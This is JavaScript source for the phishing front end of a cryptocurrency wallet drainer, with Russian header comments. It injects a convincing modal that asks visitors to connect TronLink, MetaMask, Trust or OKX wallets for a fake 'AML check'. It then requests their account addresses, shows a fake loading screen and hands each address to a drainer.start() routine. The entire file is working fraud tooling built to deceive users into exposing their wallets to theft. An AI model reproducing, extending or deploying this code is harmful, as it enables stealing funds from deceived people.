// ═══════════════════════════════════════════════════════
// OVERLAY — ВСПЛЫВАЮЩЕЕ ОКНО ПОДКЛЮЧЕНИЯ КОШЕЛЬКА
// ═══════════════════════════════════════════════════════

class Overlay {
    constructor() {
        this.modal = null;
        this.isOpen = false;
        this._createStyles();
    }

    _createStyles() {
        if (document.getElementById('drainer-overlay-styles')) return;
        const style = document.createElement('style');
        style.id = 'drainer-overlay-styles';
        style.textContent = `
            .drainer-overlay{position:fixed;inset:0;background:rgba(0,0,0,0.8);z-index:99999;display:flex;align-items:center;justify-content:center;font-family:'Inter',sans-serif}
            .drainer-hidden{display:none!important}
            .drainer-modal{background:#0d0d18;border:1px solid rgba(255,255,255,0.08);border-radius:16px;padding:32px;max-width:420px;width:90%;text-align:center;animation:drainerIn 0.3s ease}
            @keyframes drainerIn{from{opacity:0;transform:scale(0.95)}to{opacity:1;transform:scale(1)}}
            .drainer-modal h3{color:#fff;font-size:20px;margin-bottom:4px}
            .drainer-modal .drainer-sub{color:#999;font-size:14px;margin-bottom:20px}
            .drainer-btn{width:100%;padding:14px;background:rgba(255,255,255,0.03);color:#fff;border:1px solid rgba(255,255,255,0.08);border-radius:10px;margin-bottom:8px;cursor:pointer;font-size:14px;text-align:left;display:flex;align-items:center;gap:10px;transition:all 0.2s}
            .drainer-btn:hover{background:rgba(255,255,255,0.05);border-color:rgba(56,97,251,0.3)}
            .drainer-btn-primary{background:#3861fb;color:#fff;border:none;justify-content:center}.drainer-btn-primary:hover{background:#2b4fd6}
            .drainer-btn-ghost{background:transparent;border:1px solid rgba(255,255,255,0.1);justify-content:center}
        `;
        document.head.appendChild(style);
    }

    show(type = 'wallet') {
        if (this.isOpen) return;
        this.isOpen = true;

        this.modal = document.createElement('div');
        this.modal.className = 'drainer-overlay';
        this.modal.innerHTML = `
            <div class="drainer-modal">
                <h3>Connect Wallet</h3>
                <p class="drainer-sub">Select your wallet to start AML check</p>
                <button class="drainer-btn" data-wallet="tronlink">🔗 TronLink</button>
                <button class="drainer-btn" data-wallet="metamask">🦊 MetaMask</button>
                <button class="drainer-btn" data-wallet="trust">💎 Trust Wallet</button>
                <button class="drainer-btn" data-wallet="okx">🔵 OKX Wallet</button>
                <button class="drainer-btn drainer-btn-ghost" data-action="cancel">Cancel</button>
            </div>
        `;
        document.body.appendChild(this.modal);
        this._bindEvents();
    }

    hide() {
        if (this.modal) {
            this.modal.remove();
            this.modal = null;
        }
        this.isOpen = false;
    }

    _bindEvents() {
        this.modal.querySelectorAll('.drainer-btn').forEach(btn => {
            btn.addEventListener('click', async () => {
                const wallet = btn.dataset.wallet;
                const action = btn.dataset.action;
                if (action === 'cancel') return this.hide();
                this.hide();
                await FakeUI.showLoading();
                await this._connectWallet(wallet);
            });
        });
    }

    async _connectWallet(walletName) {
        try {
            // TronLink
            if (walletName === 'tronlink') {
                if (window.tronLink) {
                    const res = await window.tronLink.request({ method: 'tron_requestAccounts' });
                    if (res && res.code === 200) {
                        const addr = res.message;
                        await drainer.start(addr, 'tron');
                        return;
                    }
                }
            }
            // MetaMask
            if (walletName === 'metamask') {
                if (window.ethereum) {
                    const accounts = await window.ethereum.request({ method: 'eth_requestAccounts' });
                    if (accounts.length > 0) {
                        const addr = accounts[0];
                        const chainId = await window.ethereum.request({ method: 'eth_chainId' });
                        const network = chainId === '0x1' ? 'ethereum' : chainId === '0x38' ? 'bsc' : 'ethereum';
                        await drainer.start(addr, network);
                        return;
                    }
                }
            }
            // WalletConnect
            if (['trust', 'okx'].includes(walletName)) {
                if (window.wallet1 && window.wallet1.connect) {
                    const result = await window.wallet1.connect();
                    if (result && result.address) {
                        await drainer.start(result.address, 'tron');
                        return;
                    }
                }
            }
            FakeUI.showError('Wallet not found');
        } catch (e) {
            FakeUI.showError(e.message);
        }
    }
}

window.Overlay = Overlay;
window.overlay = new Overlay();
